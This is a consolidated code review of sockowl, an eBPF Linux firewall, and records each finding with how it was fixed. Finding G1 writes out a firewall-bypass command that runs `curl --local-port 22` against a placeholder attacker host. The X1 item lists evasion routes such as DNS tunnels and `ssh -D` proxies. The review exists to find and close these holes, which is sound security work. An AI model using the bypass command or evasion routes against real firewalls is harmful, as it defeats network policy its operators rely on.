# Fourth review of sockowl at 52caf07

Three independent read-only reviews (architect, critic, security reviewer)
on 2026-12-21. They cover the 23 commits after the third review
(`4cceabb..52caf07`): rule menu (`Request::AddRules`, `RuleTime`,
`rulemenu.rs`), open graph nodes, Esc clears filters, Log-tab block keys,
the rename from netmon to sockowl, packaging, CI and release workflows and
version 0.2.0. The architect also looked at the whole system, and the
critic compared the README claims with the code.

The findings are merged here and duplicates are removed. The source of
each finding is **A** (architect), **C** (critic) or **S** (security).
Items marked "spot-checked" were read again in the code before this file
was written.

All three reviews ran `AYA_BUILD_SKIP=1 cargo test` (237 + 23 tests pass);
`cargo clippy --all-targets` is clean. No finding of `docs/REVIEW3.md` came
back. The security review found no critical or high issue, no secret in the
diff, and no new memory, path, symlink or terminal escape problem.

Verdict: the rule menu works on its main path and rolls back fully on
error. The most important finding is older than this range: the lockout
guard lets any TCP flow with local port 22 pass all rules (G1). The rule
menu repeats the trust problem of REVIEW3 H1/H2 for allow rules (M1). The
protocol changed in 0.2.0 without a version bump (P1).

Status column: the state after the fixes of 2026-12-21 (version 0.2.1).

## Kernel guard and boot

| ID | Sev | Src | Finding | Status |
|---|---|---|---|---|
| G1 | High | C | **The SSH guard is a local port, in both directions.** `decide()` allows every TCP flow whose local port is in `GUARD` (`sockowl-ebpf/src/main.rs:407`, filled from `local_tcp_ports` in `probe.rs:923`), before rules and host blocks. A container (MASQUERADE keeps source port 22 when it is free) or a host process with `cap_net_bind_service` runs `curl --local-port 22 https://evil.example` and passes `default = "deny"`. UDP 68→67 (`is_dhcp`, `sockowl-common/src/lib.rs:398`) passes to any remote in the same way. README "The lockout guard is narrow" (line 1872) says the opposite. Spot-checked; the NAT behaviour was not tested live. Fix: guard the local port only for connections the remote opened (ingress SYN, then `DIR_IN` state), never in the connect or sendmsg hooks. Limit DHCP to broadcast or to the lease server. Add a host test for `decide`. | fixed: local-port guard only for inbound connections (no SYN without state counts as inbound); DHCP only to broadcast/multicast or inbound |
| G2 | Medium | C | **"Rules are in force from boot" is not true.** `dist/sockowld.service` has `Type=simple` with `Before=network-pre.target`, and there is no `sd_notify`. systemd counts sockowld as started at exec; programs and rules load about 3 s later. NetworkManager and early timers can connect before any rule exists. README lines 398 and 1743. Spot-checked. Fix: `Type=notify` and `READY=1` after `commit_pins` and the first `set_rules`, or change the docs. | fixed: Type=notify, READY=1 after programs and rules load |

## Rule menu

| ID | Sev | Src | Finding | Status |
|---|---|---|---|---|
| M1 | Medium | S A C | **Addresses come from names that anyone can set, and the menu does not show them.** `rulemenu::host_addrs` (`rulemenu.rs:62-80`) takes the remote address of every flow of every program whose `f.host` matches. `f.host` comes from any ClientHello SNI, then from any DNS answer, not from `trusted_hosts` (`monitor/hosts.rs:26-30`). A local program sends SNI `github.com` to 6.6.6.6; "allow all programs to github.com (3 addresses)" then allows 6.6.6.6 for all programs. The deny direction blocks an innocent address host-wide, and "always" also removes an existing rule with that match. Same class as REVIEW3 H1/H2. Fix: only trusted resolver addresses plus the selected flow's address; list the addresses in the menu. | fixed: only `trusted_host` (resolver answers) plus the selected flow; the lines list the addresses |
| M2 | Medium | C A | **A timed rule is skipped, but the status says it was added.** `add_rules` (`monitor/mod.rs:396-399`) skips a timed rule when any rule with the same action and match exists, even below a deny that hides it, or with a shorter time. The message always counts all rules (406-409). The test at `monitor/tests.rs:1075` only checks `!msg.contains("exists")`. Spot-checked. Fix: skip only when the older rule is already the first match; count the rules really inserted; say "already in force" otherwise; assert the message. | fixed: a timed or session rule replaces one like it; a kept rule without an end is reported, the count is the real one |
| M3 | Medium | C | **The selected connection's own address can miss from its rule.** `Remote::host` (`rulemenu.rs:36-44`) moves `known` to the front only when it is missing. `menu()` takes the first 16 (line 100). With 20 known addresses, an IPv6 or high address of the selected flow is cut. Spot-checked. Fix: always `retain` + `insert(0)`; add a test. | fixed: the selected address always comes first |
| M4 | Medium | A | **Profile switch fails when a session rule has the same match.** `replace` keeps temporary rules (`monitor/ruleset.rs:340-345`), then the file rule is a duplicate (`rules.rs:581-583`) and the whole `LoadProfile` rolls back. A switch also drops timed and unsaved rules without a message, while session rules stay. Fix: skip file rules that a temporary rule repeats; report dropped rules. | fixed: a session rule like a file rule gives way; dropped timed rules are counted in the reply |
| M5 | Medium | A | **Four ways to make a rule, four duplicate rules.** `add_rules` (replace or skip), ask answers (`monitor/asks.rs:144-174`, error), `AddAllowRules` for learning (`mod.rs:351-358`, one duplicate fails the batch), `block` (toggle). `Answer::Rule{always}`/`Timed{secs}` and `RuleTime` are two types for one idea. Fix: one `Rules::upsert(action, m, comment, RuleTime, Top/Bottom)` for all four; fold `AddAllowRules` into `AddRules` with the version bump of P1. | fixed: one `Rules::upsert(action, match, comment, RuleTime, Place, now)` for the rule menu, answers and learning; `Answer::Rule { allow, time: RuleTime }` replaces `Rule`/`Timed`; `AddAllowRules` is `AddRules { place: Bottom }` (VERSION 14). Toggles stay toggles |
| M6 | Medium | A | **"Deny this host" means two things.** `b` on a graph host sends `BlockHost` (name block, follows DNS). The menu's "deny all programs to github.com" adds up to 16 static `/32` rules that stop working when the CDN moves, against `MAX_RULES = 256`. Fix: for deny with no exe on a hostname, send `BlockHost` and say "(host block)". | fixed: `d` with time always on "all programs to" a hostname sends `BlockHost`; the line says "d always: host block". Allow and timed deny stay address rules (host blocks have neither) |
| M7 | Low | C | A new question closes the menu (`client.rs:51-55`). The next `a` or `d` meant for the menu then answers the question for another program. It also closes when questions are hidden. Fix: keep the menu and show a badge, or ignore answer keys for about 500 ms. | fixed: the menu stays open and keeps its keys; the status line says a question waits |
| M8 | Low | C | The inbound check for the port line uses `r.conn`, which is `None` in monitor-only mode (`client.rs:353-356`). An inbound SSH session offers "sshd to 1.2.3.4, tcp port 53422". Fix: also check for a listener on the local port. | fixed: without kernel state, an ephemeral remote port to a lower local port counts as inbound |
| M9 | Low | C | The allow hint checks only `host_pattern_blocked` (`mod.rs:413-417`), not block lists. TLS to a listed name still fails after "allow". Fix: use `host_blocked`. | fixed: `host_blocked` (patterns and lists) |
| M10 | Low | C | Graph at Container level: the menu title "container:web to X" reads like a container rule, but only "all programs" is offered. "host processes" gives the wrong reason "exe unknown". | fixed: the title says that a rule cannot name the container; "host processes" says it is no single program |
| M11 | Low | S | Exe rules from the menu and the Log-tab `P` key use the sanitized display path (`procmap.rs:435`). A path with a zero-width character becomes `?` and the rule never matches. Fix: keep the raw path for rules. | fixed: sockowld keeps the real path of a program whose path has zero-width or bidi characters and puts it into rules from UIs (`ProcCache::raw_exe`); rule lookups take the shown form (`rules::same_exe`); rules show the path sanitized |
| M12 | Low | C | One hostname uses up to 16 of 256 rule slots. Document it, or merge addresses into prefixes. | documented: README Rule menu says one hostname takes up to 16 of the 256 rule slots; deny always uses a host block instead |

## Protocol and upgrades

| ID | Sev | Src | Finding | Status |
|---|---|---|---|---|
| P1 | High | A C | **`VERSION` stayed 12, but 0.2.0 adds `Request::AddRules`.** A 0.2.0 TUI on a 0.1.0 daemon passes the hello; the first menu `a`/`d` gives `malformed line` (`daemon.rs:563`) and the TUI exits with "sockowld closed the connection". Arch does not restart sockowld on upgrade (REVIEW3 O7), so this is the normal state after `pacman -Syu`. Spot-checked in `v0.1.0` and `v0.2.0`. Fix: VERSION 13 and 0.2.1; golden-JSON test of every request and reply; answer an unknown request with a status line and keep the connection. | fixed: VERSION 13; wire test `wire_format_matches_the_version` with `sockowl/testdata/wire-requests.jsonl`. The "unknown request gives a status line" part is not done: versions must match anyway |
| P2 | Low | S A | The rename has no migration. `replaces=('netmon-git')` (`packaging/arch/PKGBUILD:21-22`) removes `netmond.service`; `/etc/netmon/rules.toml` is not read, so sockowld starts with no rules. Only old netmon-git installs; the author's machine was migrated by hand. Fix: a message in `sockowl.install` when `/etc/netmon` exists. | fixed: sockowl.install prints the copy commands when /etc/netmon exists and /etc/sockowl/rules.toml does not |

## CI, release and supply chain

| ID | Sev | Src | Finding | Status |
|---|---|---|---|---|
| R1 | Medium | S A C | **Actions and nightly are not pinned; the release is not gated.** `dtolnay/rust-toolchain@stable`/`@nightly` are branches; `actions/*@v4`, `taiki-e/install-action@v2`, `Swatinem/rust-cache@v2` are movable tags. No `rust-toolchain.toml`, so the PKGBUILD and the release build with whatever nightly exists. `release.yml` needs only `build`, not tests or the smoke test. `SHA256SUMS` is in the same release, so it does not prove who built the files. Good: `contents: read` at the top, no `pull_request_target`, `--locked`, no cache in the release. Fix: pin by SHA, pin the nightly date, `persist-credentials: false`, Dependabot for actions, `actions/attest-build-provenance`, tests and smoke as `needs:`. | fixed: actions pinned by SHA, nightly-2026-12-15 via SOCKOWL_EBPF_TOOLCHAIN, release needs ci.yml, provenance attestation, Dependabot, persist-credentials: false |
| R2 | Low | C | The CI smoke test proves the verifier accepts the programs and that traffic is counted. It never checks that a deny rule blocks. Fix: a `--rules` file that denies example.com, and a `curl` that must fail. The 5.17 minimum kernel is not tested. | fixed: deny test in the kernel job (plain and from a guarded port). The 5.17 minimum is still untested |
| R3 | Low | C | PKGBUILD `makedepends=rustup` conflicts with the `rust` package. | fixed: makedepends names `cargo` (rust and rustup provide it); prepare() stops with a message without rustup and installs the pinned nightly |

## Daemon hardening

| ID | Sev | Src | Finding | Status |
|---|---|---|---|---|
| H1 | Low | S | `ReadWritePaths=/run` with `CAP_CHOWN CAP_FOWNER` (`dist/sockowld.service:43`). Fix: `RuntimeDirectory=sockowl`, socket at `/run/sockowl/sockowl.sock`. | fixed: `RuntimeDirectory=sockowl`, socket `/run/sockowl/sockowl.sock`, no write access to /run; UIs fall back to the old socket to report the version difference |
| H2 | Low | S | Comments: no length limit, Unicode format characters accepted (`rules.rs:578`; rendered raw in `ui.rs:730,1053,1069`). Fix: 256 bytes, refuse control and format characters. | fixed: check_comment, 256 bytes, no control or format characters |
| H3 | Low | S | Notifier ("light") sessions can send every request (`daemon.rs:531-535`). Not a privilege boundary (the group is admin by design). Fix: only `Answer` from light sessions. | fixed: light sessions may send Answer and SaveRules only |

## Design (whole system)

| ID | Sev | Src | Finding | Status |
|---|---|---|---|---|
| D1 | Medium | A | Wire types are internal types (`proto.rs:7-14` imports `Collector`, `Rules`, `Answer`, ...). A field rename changes the protocol without notice; P1 is the first case. All binaries are one crate: the TUI links aya, the root daemon links ratatui. Fix: golden test now; later a `sockowl-proto` crate with explicit wire structs. | open |
| D2 | Medium | A | Size: `ui.rs` 1675 lines, `app.rs` 1432 (`App` has 51 pub fields, `on_key` about 307 lines), `client.rs::action` about 234 lines. `on_key` is a chain of modal checks in a fixed order. Fix: one `Option<Modal>` with its own `on_key`; split `ui.rs`; move `host_row_ids` out of `ui`. | fixed: `App::modal: Option<Modal>` (stream, rule menu, suggestions, profiles, capture filter, host, filter) with its own key handlers, precedence in the doc comment of `on_key` (~180 lines, was ~310); `ui.rs` split into `ui/` (mod, overlays, charts, capture, tables, rules, logs); `host_row_ids` in `app`. The ask prompt stays outside the enum: it opens at any time. `client.rs::action` not split |
| D3 | Medium | A | Three writers of `App`: `on_key`, `Client`, and `ui::draw` (writes `graph_labels/kinds/parents/targets`, `graph_sel`; `ui.rs:335-349`). The graph selection is an index, so a new node can move it between draw and key. Fix: build the graph in `Client`, select by node id like `RowId`, `ui` only reads. | fixed: `Client::refresh_graph` builds the graph when the traffic or a graph setting changes; `App::set_graph` keeps the selection on the same node (process label, label); the dot motion steps in `App::step_graph_motion`; `ui` only reads |
| D4 | Medium | A | The TUI redraws every 50 ms (`tui.rs:53,230`) and rebuilds `conn_rows` (up to 65 536 flows) and the graph each frame; snapshots come once a second. Fix: a dirty flag and a cache keyed by snapshot and view settings. | fixed: the TUI draws only after a change (key, resize, daemon message, log or usage read, graph frame) and at least once a second for timers. Demo, 10 s: 0.19 s CPU before, 0.04 s after. No row cache: rows are built once per snapshot or key |
| D5 | Low | A C | Graph open state: no total cap over all opened processes; 64 nodes in one sector overlap (`no_two_nodes_share_a_place` never runs with `open`); `Enter` on `+n more` of an open process folds it; labels of gone processes stay in `graph_open`. | fixed: one open process at a time; "+n more" of an open process says the limit |
| D6 | Low | A | New contributors: no `docs/ARCHITECTURE.md` (crate map, Action/Request/Reply flow, rule model); `AYA_BUILD_SKIP=1` binaries should say so when they refuse to run; README "Development layout" (about line 2042) names only REVIEW and REVIEW2. | fixed: docs/ARCHITECTURE.md (crates, modules, data flow, wire protocol, rule model, build and CI kernels), linked from the README layout table; Probe::load already names AYA_BUILD_SKIP |

## Docs vs. code

| ID | Sev | Src | Finding | Status |
|---|---|---|---|---|
| X1 | Low | C | The firewall Limits section does not list these bypasses together: guard ports (G1), DNS tunnels through the guarded resolver, loopback proxies (SOCKS, `ssh -D`), rootless containers via pasta/slirp4netns (the rule sees the helper exe), ICMP tunnels. DoH, ECH and QUIC are documented well. | fixed: README Limits lists these ways out |
| X2 | Low | C | "the program to anywhere" rules have `dir: None`, so they also match inbound connections to that program. The graph "last two labels" text does not mention `co.uk`-style names (`graph.rs:141-147`). "Kernels before 5.8 also need CAP_SYS_ADMIN" is moot with a 5.17 minimum. The Rule menu section does not say when a timed rule is skipped (M2). | fixed: direction note in Rule menu, co.uk note, 5.8 note removed (README and unit) |

## REVIEW3 items still open

- **O7** (Arch does not restart sockowld on upgrade): fixed with P2: `post_upgrade` runs `systemctl try-restart sockowld`, like the .deb.
- **K1** (unchecked 64-bit FNV server name hash): still worth a userspace name check. M6 pushes users to address rules, while name blocks are the stronger tool.
- **O2** (profile switch clears limits and alerts): it now also drops timed and unsaved rules (M4).
- **O3, T1**: partly fixed. T1 still lacks a profile picker test with `--rules` and a learning window test with `take()`.
- **K3, K5, O9**: documented limits, nothing new.

## Fix order (proposal)

1. **G1**: guard only remote-opened SSH connections, tighten DHCP; fix the README section. Before the Hacker News post.
2. **P1**: VERSION 13, golden-JSON test, unknown request gives a status line. Release 0.2.1 with item 1.
3. **M1, M3**: trusted addresses plus the selected flow, always keep the selected address, show addresses in the menu.
4. **M2, M4**: correct skip logic and messages; profile switch with session rules.
5. **G2**: `Type=notify` or change the boot claim.
6. **R1, R2**: pin actions and nightly, gate the release, smoke test a deny rule.
7. **M5, M6**: one `Rules::upsert`, deny-to-host as `BlockHost`, fold `AddAllowRules` into `AddRules`.
8. **D4**: dirty-flag redraw.
9. **D3, D2, D1**: graph state in `Client`, `Modal` enum, proto crate.
10. The Low items and docs (M7 to M12, P2, R3, H1 to H3, D5, D6, X1, X2).
